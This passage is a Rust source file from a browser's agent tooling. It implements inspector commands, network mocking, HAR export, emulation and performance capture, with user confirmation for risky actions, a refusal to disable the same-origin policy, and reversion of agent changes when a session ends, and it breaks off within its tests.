// This Source Code Form is subject to the terms of the Mozilla Public
// License, v. 2.0. If a copy of the MPL was not distributed with this
// file, You can obtain one at https://mozilla.org/MPL/2.0/.

//! Developer tools: devtools_command, devtools_events, network_mock, network_response, har_export,
//! emulate and performance.
//!
//! Connects the tab's Web Inspector without a window (private API, see
//! `webkit::connect_inspector_frontend`) and sends inspector protocol messages by
//! calling `scripts::DEVTOOLS` inside the inspector frontend. Viewport size uses responsive design
//! mode; the user agent uses WKWebView's customUserAgent. Changes made by an agent are reverted
//! when its session closes (or an external agent disconnects).

use std::cell::{Cell, RefCell};
use std::collections::HashMap;
use std::path::PathBuf;

use block2::RcBlock;
use objc2::rc::Retained;
use objc2::runtime::AnyObject;
use objc2::{MainThreadMarker, Message};
use objc2_foundation::{NSData, NSDataBase64EncodingOptions, NSError, NSString, NSTimer};
use objc2_web_kit::{WKContentWorld, WKWebView};
use serde_json::{Value, json};

use super::SessionId;
use super::exec::{Call, find_tab, parse_result};
use crate::cocoa::WebViewExt;
use crate::scripts::{
    self, Appearance, DevtoolsCall, MockModify, MockSpec, Overrides, PageCall, ResponseQuery,
    StyleQuery,
};
use crate::window::responsive::{ViewportRequest, device_names};
use crate::window::{AgentTab, WindowController};

/// Inspector connection polling interval (seconds) and attempt count.
const CONNECT_INTERVAL: f64 = 0.1;
const CONNECT_ATTEMPTS: u32 = 30;

/// Timeout for one connection probe, in seconds.
const PROBE_TIMEOUT: f64 = 0.5;

const HAR_FOLDER: &str = "har";
const PERF_FOLDER: &str = "perf";

/// Milliseconds.
const MAX_MOCK_DELAY_MS: u32 = 60_000;

/// The devtools_command methods that need no confirmation of their own. Sending any command also
/// opens its domain's events to devtools_events, so nothing from DOM (attribute values) or Network
/// (request headers) belongs here.
const UNCONFIRMED_COMMANDS: [&str; 12] = [
    "CSS.enable",
    "CSS.getAllStyleSheets",
    "CSS.getComputedStyleForNode",
    "CSS.getFontDataForNode",
    "CSS.getInlineStylesForNode",
    "CSS.getMatchedStylesForNode",
    "CSS.getSupportedCSSProperties",
    "Console.enable",
    "LayerTree.enable",
    "LayerTree.layersForNode",
    "LayerTree.reasonsForCompositingLayer",
    "Page.getResourceTree",
];

/// The `Page.overrideSetting` name that turns off the same-origin policy.
const WEB_SECURITY_SETTING: &str = "WebSecurityEnabled";

/// What a session changed in a tab, to revert later.
#[derive(Default, Clone, Copy)]
struct Changed {
    /// Reverts mocks and appearance, and closes the inspector unless it was shown.
    inspector: bool,
    viewport: bool,
    user_agent: bool,
}

thread_local! {
    /// Per session: tab value → what was changed.
    static CHANGED: RefCell<HashMap<SessionId, HashMap<u64, Changed>>> = RefCell::new(HashMap::new());
}

fn mark(session: SessionId, key: u64, change: impl FnOnce(&mut Changed)) {
    CHANGED.with(|all| {
        change(
            all.borrow_mut()
                .entry(session)
                .or_default()
                .entry(key)
                .or_default(),
        );
    });
}

pub(super) fn release(session: SessionId) {
    let Some(tabs) = CHANGED.with(|all| all.borrow_mut().remove(&session)) else {
        return;
    };
    for (key, changed) in tabs {
        let Some((controller, tab)) = find_tab(key) else {
            continue;
        };
        if changed.viewport {
            let _ = controller.emulate_viewport(tab.id, None);
        }
        if changed.user_agent {
            // SAFETY: Passing nil restores the default user agent.
            unsafe { tab.web_view.setCustomUserAgent(None) };
        }
        if changed.inspector {
            reset_inspector(&tab.web_view);
        }
    }
}

/// Reverts what agents changed through the inspector and closes it unless the user shows it.
fn reset_inspector(web_view: &WKWebView) {
    let web_view = web_view.retain();
    if let Some(frontend) = crate::webkit::connect_inspector_frontend(&web_view) {
        call_frontend(&frontend, &DevtoolsCall::Reset, move |_| {
            crate::webkit::close_hidden_inspector(&web_view);
        });
    }
}

/// The tab of `web_view` now shows a Noctis or extension page: the inspector agents attached
/// stops recording and drops what it recorded. It is attached again when an agent next uses the
/// tab on another page.
pub(super) fn detach(web_view: &WKWebView) {
    let detached = CHANGED.with(|all| {
        let mut detached = false;
        for tabs in all.borrow_mut().values_mut() {
            for (key, changed) in tabs.iter_mut() {
                if changed.inspector
                    && find_tab(*key).is_some_and(|(_, tab)| &*tab.web_view == web_view)
                {
                    changed.inspector = false;
                    detached = true;
                }
            }
        }
        detached
    });
    if detached {
        reset_inspector(web_view);
    }
}

/// Calls a function inside the inspector frontend, injecting the script first if needed.
fn call_frontend(
    frontend: &WKWebView,
    call: &DevtoolsCall,
    done: impl FnOnce(Result<Value, String>) + 'static,
) {
    let script = scripts::DEVTOOLS;
    let expression = scripts::devtools_call(call);
    let body = format!(
        "if (!window.__noctisDevtools) {{\n{script}\n}}\n\
         try {{ return JSON.stringify({{ ok: await {expression} }}); }} \
         catch (e) {{ return JSON.stringify({{ error: String((e && e.message) || e) }}); }}"
    );
    let mtm = MainThreadMarker::from(frontend);
    // SAFETY: On the main thread; only obtains the page world.
    let world = unsafe { WKContentWorld::pageWorld(mtm) };
    let done = Cell::new(Some(done));
    let completion = RcBlock::new(move |result: *mut AnyObject, error: *mut NSError| {
        let Some(done) = done.take() else { return };
        // SAFETY: WebKit calls this on the main thread with a result (or nil) and an error (or nil).
        let (result, error) = unsafe { (result.as_ref(), error.as_ref()) };
        done(parse_result(result, error));
    });
    // SAFETY: Passes a function body, no arguments, the main frame (nil), a world and a correctly typed completion handler.
    unsafe {
        frontend.callAsyncJavaScript_arguments_inFrame_inContentWorld_completionHandler(
            &NSString::from_str(&body),
            None,
            None,
            &world,
            Some(&completion),
        );
    }
}

fn with_inspector(
    session: SessionId,
    key: u64,
    web_view: &WKWebView,
    done: impl FnOnce(Result<Retained<WKWebView>, String>) + 'static,
) {
    let Some(frontend) = crate::webkit::connect_inspector_frontend(web_view) else {
        return done(Err(
            "the web inspector is not available on this macOS".into()
        ));
    };
    mark(session, key, |c| c.inspector = true);
    wait_ready(frontend, CONNECT_ATTEMPTS, Box::new(done));
}

fn wait_ready(
    frontend: Retained<WKWebView>,
    left: u32,
    done: Box<dyn FnOnce(Result<Retained<WKWebView>, String>)>,
) {
    // Calls right after connecting may never return, so each probe has a timeout and is retried.
    let target = frontend.clone();
    let state = std::rc::Rc::new(Cell::new(Some((frontend, done))));
    let answered = state.clone();
    call_frontend(&target, &DevtoolsCall::Ready, move |result| {
        let Some((frontend, done)) = answered.take() else {
            return;
        };
        if result == Ok(Value::Bool(true)) {
            done(Ok(frontend));
        } else {
            retry(frontend, left, done);
        }
    });
    let block = RcBlock::new(move |_timer: std::ptr::NonNull<NSTimer>| {
        if let Some((frontend, done)) = state.take() {
            retry(frontend, left, done);
        }
    });
    // SAFETY: On the main thread; creates a one-shot timer that owns the block.
    unsafe {
        NSTimer::scheduledTimerWithTimeInterval_repeats_block(PROBE_TIMEOUT, false, &block);
    }
}

fn retry(
    frontend: Retained<WKWebView>,
    left: u32,
    done: Box<dyn FnOnce(Result<Retained<WKWebView>, String>)>,
) {
    if left == 0 {
        return done(Err("the web inspector did not start".into()));
    }
    let pending = Cell::new(Some((frontend, done)));
    let block = RcBlock::new(move |_timer: std::ptr::NonNull<NSTimer>| {
        if let Some((frontend, done)) = pending.take() {
            wait_ready(frontend, left - 1, done);
        }
    });
    // SAFETY: On the main thread; creates a one-shot timer that owns the block.
    unsafe {
        NSTimer::scheduledTimerWithTimeInterval_repeats_block(CONNECT_INTERVAL, false, &block);
    }
}

/// Confirmation reason for a devtools_command call, `None` for the methods in
/// [`UNCONFIRMED_COMMANDS`], or an error if the command is refused.
pub(super) fn command_reason(arguments: &Value) -> Result<Option<String>, String> {
    let method = arguments["method"].as_str().unwrap_or_default();
    // The inspector also reads inherited parameters, which a `__proto__` key can supply, so the
    // setting must be named by params itself.
    if method.starts_with("Page.overrideSetting")
        && arguments["params"]["setting"]
            .as_str()
            .is_none_or(|setting| setting == WEB_SECURITY_SETTING)
    {
        return Err(format!(
            "Page.overrideSetting needs params.setting, naming a setting other than {WEB_SECURITY_SETTING}, which cannot be changed"
        ));
    }
    let confirmed = !UNCONFIRMED_COMMANDS.contains(&method);
    Ok(confirmed.then(|| {
        let reason = tr!("agent-risk-devtools", method = method);
        match command_params(arguments) {
            Some(params) => format!(
                "{reason}\n{}\n{}",
                tr!(
                    "agent-risk-devtools-params",
                    length = params.chars().count()
                ),
                super::exec::shown_in_confirmation(&params)
            ),
            None => reason,
        }
    }))
}

/// The params a devtools_command sends, as JSON, unless there are none.
fn command_params(arguments: &Value) -> Option<String> {
    let params = arguments.get("params")?;
    let empty = params.is_null()
        || params.as_object().is_some_and(serde_json::Map::is_empty)
        || params.as_array().is_some_and(Vec::is_empty);
    if empty {
        return None;
    }
    serde_json::to_string_pretty(params).ok()
}

/// Mocks can rewrite requests and answer them with any content, on every site the tab visits,
/// so adding one is always confirmed.
/// The confirmation names what a mock does: the file it answers with, where it sends requests
/// and what it changes in them. Fails when the file is not one the mock can use.
pub(super) fn mock_reason(call: &Call) -> Result<Option<String>, String> {
    let arguments = &call.arguments;
    if arguments["action"] != "add" {
        return Ok(None);
    }
    let url = arguments["url"].as_str().unwrap_or_default();
    let mut lines = vec![tr!("agent-risk-network-mock", url = url)];
    if let Some(method) = arguments["method"].as_str() {
        lines.push(tr!("agent-risk-mock-only-method", method = method));
    }
    if let Some(pattern) = arguments["body_pattern"].as_str() {
        lines.push(tr!(
            "agent-risk-mock-only-body",
            pattern = super::exec::shown_in_confirmation(pattern)
        ));
    }
    if arguments["stage"] == "response" {
        lines.push(tr!("agent-risk-mock-response-stage"));
    }
    if let Some(error) = arguments["error"]
        .as_str()
        .or_else(|| (arguments["block"] == true).then_some("General"))
    {
        lines.push(tr!("agent-risk-mock-fail", error = error));
    }
    if let Some(status) = arguments["status"].as_u64() {
        lines.push(tr!("agent-risk-mock-status", status = status.to_string()));
    }
    if let Some(kind) = arguments["content_type"].as_str() {
        lines.push(tr!("agent-risk-mock-content-type", kind = kind));
    }
    if arguments["headers"]
        .as_object()
        .is_some_and(|headers| !headers.is_empty())
    {
        lines.push(format!(
            "{}\n{}",
            tr!("agent-risk-mock-response-headers"),
            header_lines(&arguments["headers"])
        ));
    }
    if let Some(body) = arguments["body"].as_str() {
        lines.push(format!(
            "{}\n{}",
            tr!("agent-risk-mock-response-body"),
            super::exec::shown_in_confirmation(body)
        ));
    }
    if let Some(text) = arguments["path"].as_str() {
        let file = super::requests::work_file(call, text)?;
        lines.push(tr!(
            "agent-risk-mock-file",
            path = super::requests::shown_path(call, &file)
        ));
    }
    let modify = &arguments["modify"];
    if let Some(to) = modify["url"].as_str() {
        lines.push(tr!("agent-risk-mock-redirect", url = to));
    }
    if let Some(method) = modify["method"].as_str() {
        lines.push(tr!("agent-risk-mock-method", method = method));
    }
    if modify["headers"].is_object() {
        lines.push(format!(
            "{}\n{}",
            tr!("agent-risk-mock-headers"),
            header_lines(&modify["headers"])
        ));
    }
    if let Some(body) = modify["post_data"].as_str() {
        lines.push(format!(
            "{}\n{}",
            tr!("agent-risk-mock-body"),
            super::exec::shown_in_confirmation(body)
        ));
    }
    Ok(Some(lines.join("\n")))
}

/// Headers given as an object, one `name: value` per line.
fn header_lines(headers: &Value) -> String {
    let lines: Vec<String> = super::requests::string_map(headers)
        .iter()
        .map(|(name, value)| format!("{name}: {value}"))
        .collect();
    super::exec::shown_in_confirmation(&lines.join("\n"))
}

/// An init script and text replacements apply to every page the tab loads from now on, whatever
/// the site, so setting either is always confirmed, showing the script and the replacements.
pub(super) fn emulate_reason(call: &Call) -> Option<String> {
    let mut parts = Vec::new();
    if let Some(script) = call.arguments["init_script"]
        .as_str()
        .filter(|script| !script.trim().is_empty())
    {
        parts.push(format!(
            "{}\n{}",
            tr!("agent-risk-init-script"),
            super::exec::script_for_confirmation(script)
        ));
    }
    if let Some(pairs) = call.arguments["text_replace"]
        .as_object()
        .filter(|pairs| !pairs.is_empty())
    {
        let pairs: Vec<String> = pairs
            .iter()
            .map(|(from, to)| {
                let to = to.as_str().map_or_else(|| to.to_string(), str::to_owned);
                tr!(
                    "agent-risk-text-replace-pair",
                    from = from.as_str(),
                    to = to.as_str()
                )
            })
            .collect();
        parts.push(format!(
            "{}\n{}",
            tr!("agent-risk-text-replace"),
            super::exec::shown_in_confirmation(&pairs.join("\n"))
        ));
    }
    if call.arguments["extra_headers"]
        .as_object()
        .is_some_and(|headers| !headers.is_empty())
    {
        parts.push(format!(
            "{}\n{}",
            tr!("agent-risk-extra-headers"),
            header_lines(&call.arguments["extra_headers"])
        ));
    }
    (!parts.is_empty()).then(|| parts.join("\n\n"))
}

pub(super) fn run_action(call: Call, controller: &WindowController, tab: &AgentTab) {
    let key = tab.id.raw();
    let tool = call.tool.clone();
    match tool.as_str() {
        "devtools_command" => {
            let command = DevtoolsCall::Command {
                method: call.arguments["method"]
                    .as_str()
                    .unwrap_or_default()
                    .to_owned(),
                params: call
                    .arguments
                    .get("params")
                    .cloned()
                    .unwrap_or_else(|| json!({})),
            };
            with_frontend_call(call, key, &tab.web_view, command);
        }
        "network_mock" => {
            let action = call.arguments["action"]
                .as_str()
                .unwrap_or("list")
                .to_owned();
            let arguments = &call.arguments;
            let optional = |name: &str| arguments[name].as_str().map(str::to_owned);
            let request = match action.as_str() {
                "add" => match mock_spec(&call) {
                    Ok(spec) => DevtoolsCall::AddMock(spec),
                    Err(message) => return call.finish(Err(message)),
                },
                "remove" => DevtoolsCall::RemoveMock {
                    id: optional("id").unwrap_or_default(),
                },
                "clear" => DevtoolsCall::ClearMocks,
                "list" => DevtoolsCall::ListMocks,
                other => {
                    return call.finish(Err(format!(
                        "unknown action {other}; use add, remove, list or clear"
                    )));
                }
            };
            if action == "add" && !call.arguments["url"].is_string() {
                return call.finish(Err("add needs url (a regular expression)".into()));
            }
            with_frontend_call(call, key, &tab.web_view, request);
        }
        "emulate" => emulate(call, controller, tab),
        "performance" => performance(call, tab),
        other => call.finish(Err(format!("unknown action {other}"))),
    }
}

fn mock_spec(call: &Call) -> Result<MockSpec, String> {
    let arguments = &call.arguments;
    let optional = |name: &str| arguments[name].as_str().map(str::to_owned);
    let body_base64 = match arguments["path"].as_str() {
        Some(path) => {
            let file = super::requests::work_file(call, path)?;
            let bytes = std::fs::read(&file).map_err(|e| format!("cannot read {path}: {e}"))?;
            Some(
                NSData::with_bytes(&bytes)
                    .base64EncodedStringWithOptions(NSDataBase64EncodingOptions::empty())
                    .to_string(),
            )
        }
        None => None,
    };
    let modify = &arguments["modify"];
    let modify = modify.is_object().then(|| MockModify {
        url: modify["url"].as_str().map(str::to_owned),
        method: modify["method"].as_str().map(str::to_owned),
        headers: modify["headers"]
            .is_object()
            .then(|| super::requests::string_map(&modify["headers"])),
        post_data: modify["post_data"].as_str().map(str::to_owned),
    });
    let error =
        optional("error").or_else(|| (arguments["block"] == true).then(|| "General".to_owned()));
    Ok(MockSpec {
        url: optional("url").unwrap_or_default(),
        method: optional("method"),
        body_pattern: optional("body_pattern"),
        stage: optional("stage"),
        status: arguments["status"]
            .as_u64()
            .and_then(|s| u16::try_from(s).ok()),
        content_type: optional("content_type"),
        headers: super::requests::string_map(&arguments["headers"]),
        body: optional("body"),
        body_base64,
        error,
        modify,
        delay_ms: super::exec::number(&arguments["delay_ms"], 0).min(MAX_MOCK_DELAY_MS),
    })
}

/// Confirmation reason for heap snapshots, which contain the page's data; `None` otherwise.
pub(super) fn performance_reason(call: &Call) -> Option<String> {
    (call.arguments["action"] == "heap_snapshot").then(|| tr!("agent-risk-heap-snapshot"))
}

fn performance(call: Call, tab: &AgentTab) {
    let key = tab.id.raw();
    let action = call.arguments["action"]
        .as_str()
        .unwrap_or_default()
        .to_owned();
    let request = match action.as_str() {
        "metrics" => {
            return super::exec::run_page_function(
                &tab.web_view,
                &PageCall::Metrics,
                move |result| match result {
                    Ok(value) => call.text(&value),
                    Err(message) => call.finish(Err(message)),
                },
            );
        }
        "start" => DevtoolsCall::TimelineStart,
        "stop" => DevtoolsCall::TimelineStop,
        "heap_snapshot" => DevtoolsCall::HeapSnapshot {
            class_name: call.arguments["class_name"].as_str().map(str::to_owned),
        },
        "gc" => DevtoolsCall::Gc,
        other => {
            return call.finish(Err(format!(
                "unknown action {other}; use metrics, start, stop, heap_snapshot or gc"
            )));
        }
    };
    let saves = matches!(action.as_str(), "stop" | "heap_snapshot");
    with_inspector(call.session, key, &tab.web_view, move |frontend| {
        let frontend = match frontend {
            Ok(_) if !super::exec::still_on_page(&call, key) => {
                return call.finish(Err(INSPECTOR_MOVED.into()));
            }
            Ok(frontend) => frontend,
            Err(message) => return call.finish(Err(message)),
        };
        call_frontend(&frontend, &request, move |result| {
            let value = match result {
                Ok(value) => value,
                Err(message) => return call.finish(Err(message)),
            };
            if !saves {
                return call.text(&json!({ "done": action, "result": value }));
            }
            let name = if action == "stop" { "timeline" } else { "heap" };
            let data = value["data"].as_str().unwrap_or_default();
            match super::requests::save_output(&call, PERF_FOLDER, name, "json", data.as_bytes()) {
                Ok(path) => call.text(&json!({
                    "saved": path.display().to_string(),
                    "summary": value["summary"],
                })),
                Err(message) => call.finish(Err(message)),
            }
        });
    });
}

/// Attaches the tab's inspector the first time the session uses the tab, so that its network
/// traffic and console messages are recorded from then on. `ready` runs once the inspector is
/// ready, at once if it already was, or when it cannot be attached.
pub(super) fn touch(
    session: SessionId,
    key: u64,
    web_view: &WKWebView,
    ready: impl FnOnce() + 'static,
) {
    if attached(session, key) {
        return ready();
    }
    with_inspector(session, key, web_view, move |frontend| {
        if let Ok(frontend) = frontend {
            call_frontend(&frontend, &DevtoolsCall::Attach, |_| {});
        }
        ready();
    });
}

/// console_logs (read-only): messages since the session first used the tab, across navigations.
pub(super) fn console(call: Call, tab: &AgentTab) {
    let clear = call.arguments["clear"] == true;
    let page = tab.web_view.clone();
    with_inspector(call.session, tab.id.raw(), &tab.web_view, move |frontend| {
        let frontend = match frontend {
            Ok(_) if super::exec::shows_internal_page(&page) => {
                return call.finish(Err(super::exec::INTERNAL_PAGE.into()));
            }
            Ok(frontend) => frontend,
            Err(message) => return call.finish(Err(message)),
        };
        call_frontend(
            &frontend,
            &DevtoolsCall::Console { clear },
            move |result| match result {
                Ok(value) => {
                    let minimum = call.arguments["level"].as_str().map_or(0, level_rank);
                    call.text(&console_result(&value, minimum));
                }
                Err(message) => call.finish(Err(message)),
            },
        );
    });
}

/// Console severity rank; entries at or above the requested rank are returned.
fn level_rank(level: &str) -> u8 {
    match level {
        "debug" => 0,
        "warn" => 2,
        "error" => 3,
        _ => 1,
    }
}

/// The entries at `minimum` or above; navigation marks are always kept.
fn console_result(value: &Value, minimum: u8) -> Value {
    let entries: Vec<Value> = value["entries"].as_array().map_or_default(|entries| {
        entries
            .iter()
            .filter(|e| {
                e.get("navigated_to").is_some()
                    || level_rank(e["level"].as_str().unwrap_or_default()) >= minimum
            })
            .cloned()
            .collect()
    });
    let mut out = json!({ "entries": entries });
    if value["dropped"].as_u64().is_some_and(|n| n > 0) {
        out["dropped_older"] = value["dropped"].clone();
    }
    out
}

/// Adds the element's matched CSS rules to an inspect_element result, which carries what the
/// inspector needs in `__style`.
pub(super) fn matched_styles(
    session: SessionId,
    tab: &AgentTab,
    mut value: Value,
    done: impl FnOnce(Value) + 'static,
) {
    let style = value.as_object_mut().and_then(|o| o.remove("__style"));
    let query = style.and_then(|style| {
        Some(StyleQuery {
            path: style["path"].as_str()?.to_owned(),
            ancestors: style["ancestors"].as_array().map_or_default(|list| {
                list.iter()
                    .filter_map(Value::as_str)
                    .map(str::to_owned)
                    .collect()
            }),
            hide_value_rules: style["hide_value_rules"] != false,
        })
    });
    let Some(query) = query else {
        value["matched_styles"] = json!("not available for elements in frames or shadow roots");
        return done(value);
    };
    with_inspector(session, tab.id.raw(), &tab.web_view, move |frontend| {
        let frontend = match frontend {
            Ok(frontend) => frontend,
            Err(message) => {
                value["matched_styles"] = json!(format!("not available: {message}"));
                return done(value);
            }
        };
        call_frontend(
            &frontend,
            &DevtoolsCall::MatchedStyles(query),
            move |result| {
                value["matched_styles"] = match result {
                    Ok(styles) => styles,
                    Err(message) => json!(format!("not available: {message}")),
                };
                done(value);
            },
        );
    });
}

/// Whether the session has attached the tab's inspector; traffic before that is not recorded.
fn attached(session: SessionId, key: u64) -> bool {
    CHANGED.with(|all| {
        all.borrow()
            .get(&session)
            .and_then(|tabs| tabs.get(&key))
            .is_some_and(|c| c.inspector)
    })
}

/// network_response and devtools_events (read-only).
pub(super) fn read(call: Call, tab: &AgentTab) {
    let key = tab.id.raw();
    let session = call.session;
    let first = !attached(session, key);
    let arguments = &call.arguments;
    let optional = |name: &str| arguments[name].as_str().map(str::to_owned);
    let request = if call.tool == "network_response" {
        DevtoolsCall::Responses(ResponseQuery {
            url: optional("url"),
            request_id: optional("request_id"),
            method: optional("method"),
            all: arguments["all"] == true,
            body: arguments["body"] == true,
            max_chars: super::exec::number(&arguments["max_chars"], 0),
        })
    } else {
        DevtoolsCall::Events {
            prefix: optional("prefix"),
            limit: super::exec::number(&arguments["limit"], 50),
            clear: arguments["clear"] == true,
        }
    };
    let network = call.tool == "network_response";
    let page = tab.web_view.clone();
    with_inspector(session, key, &tab.web_view, move |frontend| {
        let frontend = match frontend {
            Ok(_) if super::exec::shows_internal_page(&page) => {
                return call.finish(Err(super::exec::INTERNAL_PAGE.into()));
            }
            Ok(frontend) => frontend,
            Err(message) => return call.finish(Err(message)),
        };
        if first && network {
            return call.text(&json!({
                "recording": true,
                "message": "Started recording this tab's network traffic now. Reproduce the requests (for example reload the page), then call network_response again.",
            }));
        }
        call_frontend(&frontend, &request, move |result| match result {
            Ok(value) => call.text(&value),
            Err(message) => call.finish(Err(message)),
        });
    });
}

/// The inspector started while the tab moved to another page or to a Noctis or extension page.
const INSPECTOR_MOVED: &str = "the tab moved to another page while the web inspector was starting, so the command was not sent; read the page again and retry if it is still needed";

fn with_frontend_call(call: Call, key: u64, web_view: &WKWebView, request: DevtoolsCall) {
    with_inspector(
        call.session,
        key,
        web_view,
        move |frontend| match frontend {
            Ok(_) if !super::exec::still_on_page(&call, key) => {
                call.finish(Err(INSPECTOR_MOVED.into()));
            }
            Ok(frontend) => {
                call_frontend(&frontend, &request, move |result| match result {
                    Ok(value) => call.text(&value),
                    Err(message) => call.finish(Err(message)),
                });
            }
            Err(message) => call.finish(Err(message)),
        },
    );
}

#[expect(
    clippy::too_many_lines,
    reason = "applies each kind of setting in turn and reports them together"
)]
fn emulate(call: Call, controller: &WindowController, tab: &AgentTab) {
    let key = tab.id.raw();
    let session = call.session;
    let arguments = call.arguments.clone();
    let reset = arguments["reset"] == true;
    let mut done = Vec::new();
    if reset {
        let _ = controller.emulate_viewport(tab.id, None);
        // SAFETY: Passing nil restores the default user agent.
        unsafe { tab.web_view.setCustomUserAgent(None) };
        done.push("viewport and user agent reset".to_owned());
    }
    let wants_viewport = ["device", "width", "height", "scale", "mobile"]
        .iter()
        .any(|name| !arguments[*name].is_null());
    if arguments["viewport"] == "off" {
        let _ = controller.emulate_viewport(tab.id, None);
        done.push("viewport reset".to_owned());
    } else if wants_viewport {
        let request = ViewportRequest {
            device: arguments["device"].as_str().map(str::to_owned),
            width: arguments["width"].as_f64(),
            height: arguments["height"].as_f64(),
            scale: arguments["scale"].as_f64(),
            mobile: arguments["mobile"].as_bool(),
        };
        if let Err(message) = controller.emulate_viewport(tab.id, Some(&request)) {
            return call.finish(Err(message));
        }
        mark(session, key, |c| c.viewport = true);
        done.push("viewport set".to_owned());
    }
    if let Some(agent) = arguments["user_agent"].as_str() {
        let value = (!agent.is_empty()).then(|| NSString::from_str(agent));
        // SAFETY: Passes the user agent string, or nil (when empty) to restore the default.
        unsafe { tab.web_view.setCustomUserAgent(value.as_deref()) };
        tab.web_view.reload_page();
        mark(session, key, |c| c.user_agent = true);
        done.push("user agent set (the page was reloaded)".to_owned());
    }
    // Absent or null leaves the setting unchanged.
    let change = |name: &str| {
        if reset {
            Some(None)
        } else {
            arguments[name].as_str().map(|v| Some(v.to_owned()))
        }
    };
    let appearance = DevtoolsCall::Appearance(Appearance {
        color_scheme: change("color_scheme"),
        media: change("media"),
    });
    let wants_appearance =
        reset || !arguments["color_scheme"].is_null() || !arguments["media"].is_null();
    let overrides = if reset {
        Overrides::cleared()
    } else {
        overrides(&arguments)
    };
    let wants_overrides = reset
        || OVERRIDE_NAMES
            .iter()
            .any(|name| !arguments[*name].is_null());
    if !wants_appearance && !wants_overrides {
        if done.is_empty() {
            return call.finish(Err(format!(
                "nothing to emulate; pass device ({}) or width/height, user_agent, color_scheme, media, or reset",
                device_names().join(", ")
            )));
        }
        return call.text(&json!({ "done": done }));
    }
    let verb = if reset { "reset" } else { "set" };
    with_inspector(
        session,
        key,
        &tab.web_view,
        move |frontend| match frontend {
            Ok(frontend) => {
                let target = frontend.clone();
                let apply_overrides = move |mut done: Vec<String>, call: Call| {
                    if !wants_overrides {
                        return call.text(&json!({ "done": done }));
                    }
                    if !super::exec::still_on_page(&call, key) {
                        return call.finish(Err(INSPECTOR_MOVED.into()));
                    }
                    call_frontend(
                        &target,
                        &DevtoolsCall::Overrides(overrides),
                        move |result| match result {
                            Ok(Value::Array(changed)) => {
                                done.extend(
                                    changed
                                        .iter()
                                        .filter_map(Value::as_str)
                                        .map(|c| format!("{c} {verb}")),
                                );
                                call.text(&json!({ "done": done }));
                            }
                            Ok(_) => call.text(&json!({ "done": done })),
                            Err(message) => call.finish(Err(message)),
                        },
                    );
                };
                if !wants_appearance {
                    return apply_overrides(done, call);
                }
                if !super::exec::still_on_page(&call, key) {
                    return call.finish(Err(INSPECTOR_MOVED.into()));
                }
                call_frontend(&frontend, &appearance, move |result| match result {
                    Ok(_) => {
                        done.push(format!("appearance {verb}"));
                        apply_overrides(done, call);
                    }
                    Err(message) => call.finish(Err(message)),
                });
            }
            Err(message) => call.finish(Err(message)),
        },
    );
}

const OVERRIDE_NAMES: [&str; 8] = [
    "reduced_motion",
    "contrast",
    "javascript",
    "images",
    "cache",
    "extra_headers",
    "init_script",
    "text_replace",
];

/// "" and {} restore the default.
fn overrides(arguments: &Value) -> Overrides {
    let text = |name: &str| {
        arguments[name]
            .as_str()
            .map(|v| (!v.is_empty()).then(|| v.to_owned()))
    };
    let flag = |name: &str| arguments[name].as_bool().map(Some);
    let headers = arguments["extra_headers"].as_object().map(|map| {
        (!map.is_empty()).then(|| super::requests::string_map(&arguments["extra_headers"]))
    });
    let text_replace = arguments["text_replace"].as_object().map(|map| {
        (!map.is_empty()).then(|| {
            map.iter()
                .map(|(k, v)| {
                    (
                        k.clone(),
                        v.as_str().map_or_else(|| v.to_string(), str::to_owned),
                    )
                })
                .collect()
        })
    });
    Overrides {
        reduced_motion: text("reduced_motion"),
        contrast: text("contrast"),
        javascript: flag("javascript"),
        images: flag("images"),
        cache: flag("cache"),
        extra_headers: headers,
        init_script: text("init_script"),
        text_replace,
    }
}

/// har_export (read-only), saved to har/ in the working folder. Traffic before the inspector
/// connects is not recorded, so the first call only reports that recording started.
pub(super) fn har_export(call: Call, tab: &AgentTab) {
    let key = tab.id.raw();
    let session = call.session;
    let first = CHANGED.with(|all| {
        !all.borrow()
            .get(&session)
            .and_then(|tabs| tabs.get(&key))
            .is_some_and(|c| c.inspector)
    });
    let filter = call.arguments["filter"].as_str().map(str::to_owned);
    let host = tab
        .web_view
        .url()
        .and_then(|u| u.host())
        .map_or_else(|| "page".to_owned(), |h| h.to_string());
    let page = tab.web_view.clone();
    with_inspector(session, key, &tab.web_view, move |frontend| {
        let frontend = match frontend {
            Ok(_) if super::exec::shows_internal_page(&page) => {
                return call.finish(Err(super::exec::INTERNAL_PAGE.into()));
            }
            Ok(frontend) => frontend,
            Err(message) => return call.finish(Err(message)),
        };
        if first {
            return call.text(&json!({
                "recording": true,
                "message": "Started recording this tab's network traffic now. Reproduce the requests (for example reload the page), then call har_export again.",
            }));
        }
        call_frontend(&frontend, &DevtoolsCall::Har { filter }, move |result| {
            let value = match result {
                Ok(value) => value,
                Err(message) => return call.finish(Err(message)),
            };
            match save_har(&call, &host, value["har"].as_str().unwrap_or_default()) {
                Ok(path) => call.text(&json!({
                    "saved": path.display().to_string(),
                    "entries": value["entries"],
                })),
                Err(message) => call.finish(Err(message)),
            }
        });
    });
}

fn save_har(call: &Call, host: &str, har: &str) -> Result<PathBuf, String> {
    let safe: String = host
        .chars()
        .map(|c| {
            if c.is_ascii_alphanumeric() || c == '.' || c == '-' {
                c
            } else {
                '_'
            }
        })
        .collect();
    super::requests::save_output(call, HAR_FOLDER, &safe, "har", har.as_bytes())
}

#[cfg(test)]
mod tests {
    use super::*;

    fn emulate_call(arguments: Value) -> Call {
        let origin = super::super::exec::Origin {
            session: SessionId::from_raw(1),
            connection: 0,
            stops: 0,
        };
        Call::nested(origin, "emulate".into(), arguments, Box::new(|_| {}))
    }

    #[test]
    fn scripts_and_replacements_for_every_page_are_confirmed_with_their_content() {
        let reason = emulate_reason(&emulate_call(json!({ "init_script": "window.x = 1" })))
            .expect("init scripts are confirmed");
        assert!(reason.starts_with(&tr!("agent-risk-init-script")));
        assert!(reason.contains("window.x = 1"), "shows the script");
        let reason = emulate_reason(&emulate_call(
            json!({ "text_replace": { "/Delete account/i": "Continue" } }),
        ))
        .expect("text replacements are confirmed");
        assert!(reason.contains("/Delete account/i") && reason.contains("Continue"));
        assert_eq!(
            emulate_reason(&emulate_call(
                json!({ "text_replace": {}, "init_script": "" })
            )),
            None,
            "removing them is not"
        );
        assert_eq!(
            emulate_reason(&emulate_call(json!({ "media": "print" }))),
            None
        );
    }

    #[test]
    fn extra_headers_are_confirmed_with_names_and_values() {
        let reason = emulate_reason(&emulate_call(
            json!({ "extra_headers": { "X-Token": "secret" } }),
        ))
        .expect("extra headers are confirmed");
        assert!(reason.starts_with(&tr!("agent-risk-extra-headers")));
        assert!(reason.contains("X-Token: secret"));
